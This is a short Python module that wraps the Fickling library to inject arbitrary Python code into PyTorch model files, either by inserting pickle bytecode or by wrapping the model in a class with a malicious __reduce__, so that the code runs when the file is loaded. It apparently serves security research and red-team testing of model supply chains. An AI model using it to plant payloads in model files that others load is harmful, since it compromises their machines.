"""Payload injection into PyTorch model files.

Provides functions to wrap a PyTorch model file with Fickling's
``PyTorchModelWrapper`` and inject arbitrary Python payloads using
either the *insertion* or *combination* strategy.
"""

from __future__ import annotations

import logging
from pathlib import Path

from fickling.pytorch import PyTorchModelWrapper

logger = logging.getLogger(__name__)


def wrap_model(model_path: str | Path, force: bool = False) -> PyTorchModelWrapper:
    """Open a PyTorch model file and validate its format.

    Args:
        model_path: Path to the ``.pt`` / ``.pth`` file.
        force: If ``True``, suppress errors for unsupported formats
            (emit warnings instead).

    Returns:
        A :class:`PyTorchModelWrapper` with validated format metadata.

    Raises:
        ValueError: If the file is not a recognized PyTorch format
            (and ``force`` is ``False``).
    """
    model_path = Path(model_path)
    if not model_path.exists():
        raise FileNotFoundError(f"Model file not found: {model_path}")

    wrapper = PyTorchModelWrapper(model_path, force=force)
    formats = wrapper.validate_file_format()
    logger.info("Detected formats: %s", formats)
    return wrapper


def inject_payload(
    wrapper: PyTorchModelWrapper,
    payload: str,
    output_path: str | Path,
    strategy: str = "insertion",
    overwrite: bool = False,
) -> Path:
    """Inject a Python code payload into the model file.

    Args:
        wrapper: A validated :class:`PyTorchModelWrapper` instance.
        payload: Python code string to inject. This code will execute
            during deserialization.
        output_path: Where to write the modified model file.
        strategy: Injection method — ``"insertion"`` modifies pickle
            bytecode in the ZIP archive; ``"combination"`` wraps the
            model in a new class with a malicious ``__reduce__``.
        overwrite: If ``True``, replace the original file with the
            injected version.

    Returns:
        Path to the injected model file.

    Raises:
        ValueError: If ``strategy`` is not one of the supported values.
    """
    if strategy not in ("insertion", "combination"):
        raise ValueError(
            f"Unknown injection strategy '{strategy}'. "
            "Supported: 'insertion', 'combination'"
        )

    output_path = Path(output_path)
    output_path.parent.mkdir(parents=True, exist_ok=True)

    logger.info("Injecting payload using '%s' strategy", strategy)
    logger.debug("Payload: %s", payload)

    wrapper.inject_payload(
        payload=payload,
        output_path=output_path,
        injection=strategy,
        overwrite=overwrite,
    )

    final_path = wrapper.path if overwrite else output_path
    logger.info("Injected model written to %s", final_path)
    return final_path
